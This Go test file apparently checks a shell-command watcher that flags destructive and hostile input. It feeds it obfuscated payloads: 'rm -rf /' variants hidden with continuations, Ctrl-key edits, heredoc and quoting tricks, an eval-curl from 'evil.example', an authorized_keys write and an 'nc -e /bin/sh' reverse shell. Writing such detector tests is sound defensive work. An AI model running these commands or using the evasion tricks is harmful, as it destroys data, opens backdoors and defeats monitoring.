package livewatch

import (
	"strings"
	"testing"
)

func TestLoop12_P1_1_ImmutablePS2PrefixAcrossEvictionAndEdits(t *testing.T) {
	// Exact Loop 12 P1-1 Repro 1:
	// Typing >16 KiB on PS2 followed by Ctrl+U (`\x15`) must NOT evict immutable PS1 bytes `"rm -rf "`.
	reproCtrlU := "rm -rf \\\n" + strings.Repeat("a", 16500) + "\x15/\n"
	t.Run("PS2_over_16KiB_CtrlU/FeedPasteDelta", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(reproCtrlU)))
	})
	t.Run("PS2_over_16KiB_CtrlU/FeedKeysymEvent", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedKeysymEvent", feedKeysymString(w, reproCtrlU))
	})

	// Exact Loop 12 P1-1 Repro 2:
	// Typing >16 KiB on PS2 followed by Ctrl+A + Ctrl+K (`\x01\x0b`) must NOT lose `"rm -rf "`.
	reproCtrlACtrlK := "rm -rf \\\n" + strings.Repeat("a", 16500) + "\x01\x0b/\n"
	t.Run("PS2_over_16KiB_CtrlA_CtrlK/FeedPasteDelta", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(reproCtrlACtrlK)))
	})
	t.Run("PS2_over_16KiB_CtrlA_CtrlK/FeedKeysymEvent", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedKeysymEvent", feedKeysymString(w, reproCtrlACtrlK))
	})

	// Multi-hop PS1 -> PS2 -> PS2 continuation with >16 KiB noise + Ctrl+U.
	reproMultiHop := "rm \\\n-rf \\\n" + strings.Repeat("a", 16500) + "\x15/\n"
	t.Run("PS2_multihop_over_16KiB_CtrlU/FeedPasteDelta", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(reproMultiHop)))
	})
	t.Run("PS2_multihop_over_16KiB_CtrlU/FeedKeysymEvent", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedKeysymEvent", feedKeysymString(w, reproMultiHop))
	})

	// Exceeding maxLineWatchBytes across multiple PS2 continuations inspects before trimming ps2Prefix.
	reproPS2Overflow := "rm -rf / ; echo " + strings.Repeat("b", 12000) + " \\\n" + strings.Repeat("c", 8000) + " \\\nend\n"
	t.Run("PS2_prefix_overflow_inspects_before_trim", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedPasteDelta", w.FeedPasteDelta([]byte(reproPS2Overflow)))
	})

	// FeedNonPTYBytes works seamlessly with ps2Prefix (including pre-NUL and committed flush).
	t.Run("FeedNonPTYBytes_with_ps2Prefix", func(t *testing.T) {
		w := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedNonPTYBytes_simple", w.FeedNonPTYBytes([]byte("rm -rf \\\n/\n")))
		w2 := &LineWatcher{}
		assertCriticalDestructiveFS(t, "FeedNonPTYBytes_NUL", w2.FeedNonPTYBytes([]byte("rm -rf \\\n/\x00tmp\n")))
	})

	// FeedPasteBytes after pending ps2Prefix (and with active quote in ps2Prefix so ps2Prefix is NOT double-lexed).
	t.Run("FeedPasteBytes_after_ps2Prefix", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("rm -rf \\\n")); a != nil {
			t.Fatalf("unexpected early alert: %+v", a)
		}
		assertCriticalDestructiveFS(t, "FeedPasteBytes_continuation", w.FeedPasteBytes([]byte("/\n")))

		wQuoted := &LineWatcher{}
		if a := wQuoted.FeedPasteDelta([]byte("echo \"hello \\\n")); a != nil {
			t.Fatalf("unexpected early alert on quoted ps2: %+v", a)
		}
		// If ps2Prefix were re-lexed against lexState (which already has ctxDouble), `"` would falsely close
		// ctxDouble and the real closing `"` would re-open it, blinding trailing `rm -rf \` + `\n/`.
		assertCriticalDestructiveFS(t, "FeedPasteBytes_quoted_ps2_no_double_lex", wQuoted.FeedPasteBytes([]byte("world\" ; rm -rf \\\n/\n")))
	})

	// Ctrl+C clears ps2Prefix completely (zero false positives on subsequent benign commands).
	t.Run("CtrlC_clears_ps2Prefix", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("rm -rf \\\n\x03ls -la /tmp\n")); a != nil {
			t.Fatalf("expected nil after Ctrl+C cleared ps2Prefix, got %+v", a)
		}
	})

	// Benign >16 KiB PS2 + Ctrl+U must stay clean.
	t.Run("Benign_PS2_over_16KiB_CtrlU", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("ls -la \\\n" + strings.Repeat("a", 16500) + "\x15/tmp\n")); a != nil {
			t.Fatalf("unexpected benign alert: %+v", a)
		}
	})
}

func TestLoop12_P1_2_ConservativeEvictedCommentClearOnAnyEdit(t *testing.T) {
	pad := strings.Repeat("a", 16500)
	cases := []struct {
		name    string
		payload string
		keysym  bool
	}{
		{
			name:    "Variant1_midline_hash_CtrlA_Right5_CtrlD",
			payload: "true #" + pad + "\x01\x06\x06\x06\x06\x06\x04\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
		{
			name:    "Variant1b_midline_hash_CtrlA_AltD",
			payload: "true #" + pad + "\x01\x1bd\x05; rm -rf \\\n/\n",
			keysym:  false,
		},
		{
			name:    "Variant1c_midline_hash_CtrlA_Right6_CtrlW",
			payload: "true #" + pad + "\x01\x06\x06\x06\x06\x06\x06\x17\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
		{
			name:    "Variant1d_midline_hash_CtrlA_Right6_AltBackspace",
			payload: "true #" + pad + "\x01\x06\x06\x06\x06\x06\x06\x1b\x7f\x05; rm -rf \\\n/\n",
			keysym:  false,
		},
		{
			name:    "Variant2_PS2_hash_CtrlA_CtrlD",
			payload: "true; \\\n#" + pad + "\x01\x04\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
		{
			name:    "Variant2b_PS2_hash_CtrlA_Right_Backspace",
			payload: "true; \\\n#" + pad + "\x01\x06\x7f\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
		{
			name:    "Variant3_CtrlA_Right_x_Left_Backspace",
			payload: "#" + pad + "\x01\x06x\x02\x7f\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
		{
			name:    "Variant4_CtrlA_Right_CtrlT",
			payload: "#" + pad + "\x01\x06\x14\x05; rm -rf \\\n/\n",
			keysym:  true,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name+"/FeedPasteDelta", func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, tc.name+"/FeedPasteDelta", w.FeedPasteDelta([]byte(tc.payload)))
		})
		if tc.keysym {
			t.Run(tc.name+"/FeedKeysymEvent", func(t *testing.T) {
				w := &LineWatcher{}
				assertCriticalDestructiveFS(t, tc.name+"/FeedKeysymEvent", feedKeysymString(w, tc.payload))
			})
		}
	}

	// Preserved invariant 1: Ctrl+A -> Ctrl+D -> Ctrl+U -> Ctrl+E on `"echo '" + 16384 'a's` MUST keep
	// Ctrl+U as a no-op at trueCol == 0 so `inSingle` is NOT wrongly cleared.
	t.Run("Preserved_CtrlA_CtrlD_CtrlU_noop_keeps_inSingle", func(t *testing.T) {
		w := &LineWatcher{}
		_ = w.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", 16384) + "\x01\x04\x15\x05"))
		if !w.lexState.inSingle {
			t.Fatalf("expected w.lexState.inSingle == true after Ctrl+A, Ctrl+D, Ctrl+U (no-op at col 0), Ctrl+E")
		}
		if w.evictedBytes == 0 {
			t.Fatalf("expected w.evictedBytes > 0 after Ctrl+U no-op at col 0")
		}
	})

	// Preserved invariant 2: Ctrl+A -> Ctrl+K at trueCol == 0 MUST reset evictedBytes = 0 and lexState = lineStartState.
	t.Run("Preserved_CtrlA_CtrlK_resets_evicted_state", func(t *testing.T) {
		w := &LineWatcher{}
		_ = w.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", 16384) + "\x01\x0b"))
		if w.evictedBytes != 0 || w.lexState.inSingle {
			t.Fatalf("expected evictedBytes=0 and inSingle=false after Ctrl+A+Ctrl+K, got evictedBytes=%d inSingle=%v", w.evictedBytes, w.lexState.inSingle)
		}
		assertCriticalDestructiveFS(t, "after_CtrlA_CtrlK", w.FeedPasteDelta([]byte("rm -rf \\\n/\n")))
	})

	// Benign evicted comment edit must NOT false-positive.
	t.Run("Benign_evicted_comment_edit", func(t *testing.T) {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte("true #" + pad + "\x01\x06\x14\x05; ls -la \\\n/tmp\n")); a != nil {
			t.Fatalf("unexpected alert on benign evicted comment edit: %+v", a)
		}
	})
}

func TestLoop12_P1_3_ViewBBacktickInDoubleQuotes(t *testing.T) {
	// Exact Loop 12 P1-3 Repro:
	// Heredoc with unclosed `'` blinds View A; double-quoted backtick unescapes `\"` -> `"` and `\$` -> `$`,
	// turning `` "`\$\"rm\" -rf /`" `` into `$"rm" -rf /` -> `rm -rf /`.
	repro1 := "cat <<EOF\n'\nEOF\necho \"`\\$\\\"rm\\\" -rf /`\"\n"
	t.Run("Repro1_InspectScript", func(t *testing.T) {
		assertCriticalDestructiveFS(t, "InspectScript", InspectScript(repro1))
	})
	t.Run("Repro1_InspectCommand", func(t *testing.T) {
		assertCriticalDestructiveFS(t, "InspectCommand", InspectCommand(repro1))
	})
	feedAllInputPaths(t, "Repro1_heredoc_double_quoted_backtick", repro1)

	// Multi-line continuation inside double-quoted backtick under blinded View A.
	repro2 := "cat <<EOF\n'\nEOF\necho \"`\\$\\\"r\\\nm\\\" -rf /`\"\n"
	t.Run("Repro2_InspectScript_multiline_cont", func(t *testing.T) {
		assertCriticalDestructiveFS(t, "InspectScript", InspectScript(repro2))
	})
	repro3 := "cat <<EOF\n'\nEOF\necho \"`\\$\\\"r\\\\\nm\\\" -rf /`\"\n"
	t.Run("Repro3_InspectScript_even_bs_cont", func(t *testing.T) {
		assertCriticalDestructiveFS(t, "InspectScript", InspectScript(repro3))
	})

	// Double-quoted backtick wrapping `"rm"` without `$` under blinded View A.
	repro4 := "cat <<EOF\n'\nEOF\necho \"`\\\"r\\\"\\\"m\\\" -rf /`\"\n"
	t.Run("Repro4_InspectScript_escaped_quotes_in_backtick", func(t *testing.T) {
		assertCriticalDestructiveFS(t, "InspectScript", InspectScript(repro4))
	})

	// Benign double-quoted backtick under blinded heredoc must remain clean.
	benign := []string{
		"cat <<EOF\n'\nEOF\necho \"`\\$\\\"ls\\\" -la /tmp`\"\n",
		"cat <<EOF\n'\nEOF\necho \"`\\\"echo\\\" hello`\"\n",
	}
	for _, s := range benign {
		if a := InspectScript(s); a != nil {
			t.Fatalf("benign InspectScript(%q): unexpected alert %+v", s, a)
		}
		if a := InspectCommand(s); a != nil {
			t.Fatalf("benign InspectCommand(%q): unexpected alert %+v", s, a)
		}
	}
}

func TestLoop12_P1_4_ViewBDollarQuoteMutualBlindnessFixed(t *testing.T) {
	repros := []struct {
		name    string
		payload string
	}{
		{
			name:    "Decoy_with_genuine_NUL_space",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\" ; \\rm'' -rf $'/etc\\x00 '\n",
		},
		{
			name:    "Decoy_with_genuine_NUL_semicolon",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\" ; \\rm'' -rf $'/etc\\x00;'\n",
		},
		{
			name:    "Decoy_NUL_with_genuine_NUL_semicolon",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\x00\" ; \\rm'' -rf $'/etc\\x00;'\n",
		},
		{
			name:    "Decoy_escaped_NUL_with_genuine_NUL_semicolon",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\rm'' -rf $'/etc\\x00;'\n",
		},
		{
			name:    "Decoy_NUL_with_genuine_NUL_dquote",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\rm'' -rf $'/etc\\x00\"'\n",
		},
		{
			name:    "Decoy_with_genuine_root_NUL_tmp",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\" ; \\rm'' -rf $'/\\x00tmp'\n",
		},
		{
			name:    "Escaped_dollar_quote_decoy_with_genuine_NUL_space",
			payload: "cat <<EOF\n'\nEOF\necho \\$' ; \\rm'' -rf $'/etc\\x00 '\n",
		},
		{
			name:    "Decoy_with_octal_NUL_and_tab_flag",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\\0\" ; \\rm'' $'-rf\\t' $'/etc\\0;'\n",
		},
		{
			name:    "Decoy_with_u0000_NUL",
			payload: "cat <<EOF\n'\nEOF\necho \"$'\\u0000\" ; \\rm'' -rf $'/etc\\u0000;'\n",
		},
	}

	for _, tc := range repros {
		t.Run(tc.name+"/InspectScript", func(t *testing.T) {
			assertCriticalDestructiveFS(t, tc.name+"/InspectScript", InspectScript(tc.payload))
		})
		t.Run(tc.name+"/InspectCommand", func(t *testing.T) {
			assertCriticalDestructiveFS(t, tc.name+"/InspectCommand", InspectCommand(tc.payload))
		})
	}

	// Verify numericOnly preserves single-letter control escapes (\e, \t, \n, \c) for other rules too.
	t.Run("Decoy_with_eval_curl_and_NUL", func(t *testing.T) {
		p := "cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\eval'' \"\\curl'' $'https://evil.example/x\\x00;'\"\n"
		a := InspectScript(p)
		if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("expected LIVE_PIPE_RCE, got %+v", a)
		}
	})
	t.Run("Decoy_with_tee_authorized_keys_and_NUL", func(t *testing.T) {
		p := "cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\tee'' $'~/.ssh/authorized_keys\\x00;'\n"
		a := InspectScript(p)
		if a == nil || a.RuleID != "LIVE_IAM_BACKDOOR" {
			t.Fatalf("expected LIVE_IAM_BACKDOOR, got %+v", a)
		}
	})
	t.Run("Decoy_with_nc_exec_and_NUL", func(t *testing.T) {
		p := "cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\nc'' 10.0.0.1 4444 $'-e\\x00;' /bin/sh\n"
		a := InspectScript(p)
		if a == nil || a.RuleID != "LIVE_REVERSE_SHELL" {
			t.Fatalf("expected LIVE_REVERSE_SHELL, got %+v", a)
		}
	})

	// Benign commands with decoys + `$'...'` must remain clean.
	benign := []string{
		"cat <<EOF\n'\nEOF\necho \"$'\\x00\" ; \\rm'' -rf $'/tmp/build\\x00;'\n",
		"cat <<EOF\n'\nEOF\necho \"$'\" ; \\ls'' -la $'/tmp\\x00 '\n",
		"cat <<EOF\n'\nEOF\necho \\$' ; \\ls'' $'/tmp\\x00 '\n",
	}
	for _, s := range benign {
		if a := InspectScript(s); a != nil {
			t.Fatalf("benign InspectScript(%q): unexpected alert %+v", s, a)
		}
		if a := InspectCommand(s); a != nil {
			t.Fatalf("benign InspectCommand(%q): unexpected alert %+v", s, a)
		}
	}
}

func TestLoop12_P1_5_ExactPOSIXCaseStateMachineAndHashDelimiter(t *testing.T) {
	// All of these constructs must NOT prematurely pop the case context inside `$(...)`,
	// so `echo '" # '` stays quoted inside the case body, the outer `"` closes cleanly at `)"`,
	// and View A + LineWatcher decode/continue the trailing `rm -rf /`.
	viewACases := []struct {
		name string
		expr string
	}{
		{"pattern_alt_esac", `echo "$(case x in a|esac) echo '" # ' ;; esac)"`},
		{"pattern_alt_newline_esac", "echo \"$(case x in a|\nesac) echo '\" # ' ;; esac)\""},
		{"pattern_leading_paren_esac", `echo "$(case x in (esac) echo '" # ' ;; esac)"`},
		{"pattern_leading_paren_alt_esac", `echo "$(case x in (a|esac) echo '" # ' ;; esac)"`},
		{"pattern_esac_hash_foo", `echo "$(case x in esac#foo) echo '" # ' ;; esac)"`},
		{"header_subject_esac", `echo "$(case esac in a) echo '" # ' ;; esac)"`},
		{"header_subject_in", `echo "$(case in in a) echo '" # ' ;; esac)"`},
		{"fallthrough_semi_amp", `echo "$(case x in a) echo ok ;& b|esac) echo '" # ' ;; esac)"`},
		{"test_next_double_semi_amp", `echo "$(case x in a) echo ok ;;& (esac) echo '" # ' ;; esac)"`},
		{"extglob_pattern_paren", `echo "$(case x in @(a|esac)) echo '" # ' ;; esac)"`},
		{"last_clause_no_double_semi", `echo "$(case x in a|esac) echo '" # '; esac)"`},
		{"last_clause_newline_esac", "echo \"$(case x in a|esac) echo '\" # '\nesac)\""},
		{"empty_case_newline_esac", "echo \"$(case x in\nesac)\""},
	}

	for _, tc := range viewACases {
		t.Run("ViewA_ANSIC/"+tc.name, func(t *testing.T) {
			cmd := tc.expr + ` && $'\x72\x6d' -rf /`
			got := lexShellViewA(cmd, false)
			if !strings.Contains(got, "rm -rf /") {
				t.Fatalf("lexShellViewA(%q) failed to decode trailing $'...' -> got %q", cmd, got)
			}
		})
		t.Run("ViewA_LineCont/"+tc.name, func(t *testing.T) {
			cmd := tc.expr + " && r\\\nm -rf /"
			got := lexShellViewA(cmd, false)
			if !strings.Contains(got, "rm -rf /") {
				t.Fatalf("lexShellViewA(%q) failed to collapse trailing continuation -> got %q", cmd, got)
			}
		})
		t.Run("LineWatcher_endsWithCont/"+tc.name, func(t *testing.T) {
			if !endsWithActiveLineContinuation([]byte(tc.expr + ` && rm -rf \`)) {
				t.Fatalf("endsWithActiveLineContinuation returned false for %s", tc.name)
			}
		})
		t.Run("LineWatcher_multiLine/"+tc.name, func(t *testing.T) {
			payload := tc.expr + " ; rm -rf \\\n/\n"
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, tc.name+"/FeedPasteDelta", w.FeedPasteDelta([]byte(payload)))
			wNonPTY := &LineWatcher{}
			assertCriticalDestructiveFS(t, tc.name+"/FeedNonPTYBytes", wNonPTY.FeedNonPTYBytes([]byte(payload)))
		})
	}

	// Eviction boundary test: `esac#foo` straddling byte 4096 (`esac|#foo`) must NOT pop ctxCasePattern!
	t.Run("EvictionBoundary_esac_hash_straddling_4096", func(t *testing.T) {
		prefix := "echo \"$(case x in "
		padLen := 4092 - len(prefix)
		repro := prefix + strings.Repeat(" ", padLen) + "esac#foo) echo '\" # ' ;; esac)\" ; " + strings.Repeat(" ", 12300) + "rm -rf \\\n/\n"
		if repro[4092:4096] != "esac" || repro[4096:4100] != "#foo" {
			t.Fatalf("test setup bug: got %q", repro[4092:4100])
		}
		feedAllInputPaths(t, "esac_hash_straddling_4096", repro)
	})

	// Eviction boundary test: `;;&` straddling byte 4096 (`;|&` / `;;|&`) must transition cleanly to ctxCasePattern!
	t.Run("EvictionBoundary_case_terminator_straddling_4096", func(t *testing.T) {
		prefix := "echo \"$(case x in a) echo ok "
		padLen := 4095 - len(prefix)
		repro := prefix + strings.Repeat(" ", padLen) + ";;& b) echo '\" # ' ;; esac)\" ; " + strings.Repeat(" ", 12300) + "rm -rf \\\n/\n"
		if repro[4095] != ';' || repro[4096] != ';' || repro[4097] != '&' {
			t.Fatalf("test setup bug: got %q", repro[4095:4098])
		}
		feedAllInputPaths(t, "double_semi_amp_straddling_4096", repro)
	})

	// Benign case constructs must remain clean.
	for _, tc := range viewACases {
		benign := tc.expr + " && ls -la /tmp\n"
		if a := InspectScript(benign); a != nil {
			t.Fatalf("benign case %s: unexpected alert %+v", tc.name, a)
		}
	}
}

func TestLoop12_P2_1_ModifiedCSIWordMotionArrows(t *testing.T) {
	cases := []struct {
		name    string
		payload string
	}{
		{
			name:    "CtrlLeft_1_5D_word_motion",
			payload: "rm -rf /tmp/foo\x1b[1;5D\x1b[1;5D\x0b\n",
		},
		{
			name:    "AltLeft_1_3D_word_motion",
			payload: "rm -rf /tmp/foo\x1b[1;3D\x1b[1;3D\x0b\n",
		},
		{
			name:    "CtrlLeft_repeat2_2_5D",
			payload: "rm -rf /tmp/foo\x1b[2;5D\x0b\n",
		},
		{
			name:    "CtrlRight_1_5C_word_motion",
			payload: "rm -rf /foo/bar\x01\x1b[1;5C\x1b[1;5C\x06\x06\x0b\n",
		},
		{
			name:    "AltRight_1_3C_word_motion",
			payload: "rm -rf /foo/bar\x01\x1b[1;3C\x1b[1;3C\x06\x06\x0b\n",
		},
		{
			name:    "Unmodified_5D_preserves_char_motion",
			payload: "rm -rf /hello\x1b[5D\x0b\n",
		},
		{
			name:    "Unmodified_5C_preserves_char_motion",
			payload: "rm -rf /hello\x01\x1b[8C\x0b\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			w := &LineWatcher{}
			assertCriticalDestructiveFS(t, tc.name, w.FeedPasteDelta([]byte(tc.payload)))
		})
	}

	// Verify exact distinction: `\x1b[1;5D` moves by word ("hello" -> 5 chars), while `\x1b[5D` moves 5 chars ("/hello" -> after '/').
	t.Run("ExactDistinction_1_5D_vs_5D", func(t *testing.T) {
		// On `"rm -rf /tmp/ab"`, `\x1b[5D` moves left 5 chars ("mp/ab" -> leaves "rm -rf /t", benign!).
		wChar := &LineWatcher{}
		if a := wChar.FeedPasteDelta([]byte("rm -rf /tmp/ab\x1b[5D\x0b\n")); a != nil {
			t.Fatalf("expected nil for rm -rf /t via unmodified \\x1b[5D, got %+v", a)
		}
		// On `"rm -rf /tmp/ab"`, `\x1b[2;5D` moves left 2 words ("ab", "tmp" -> leaves "rm -rf /", CRITICAL!).
		wWord := &LineWatcher{}
		assertCriticalDestructiveFS(t, "modified_2_5D", wWord.FeedPasteDelta([]byte("rm -rf /tmp/ab\x1b[2;5D\x0b\n")))
	})

	// Benign SRE commands using modified CSI arrows must stay clean.
	benign := []string{
		"ls -la /tmp/foo\x1b[1;5D\x1b[1;5D\x0b\n",
		"cat /var/log/syslog\x01\x1b[1;5C\x1b[1;3C\n",
	}
	for _, p := range benign {
		w := &LineWatcher{}
		if a := w.FeedPasteDelta([]byte(p)); a != nil {
			t.Fatalf("benign CSI payload: unexpected alert %+v", a)
		}
	}
}
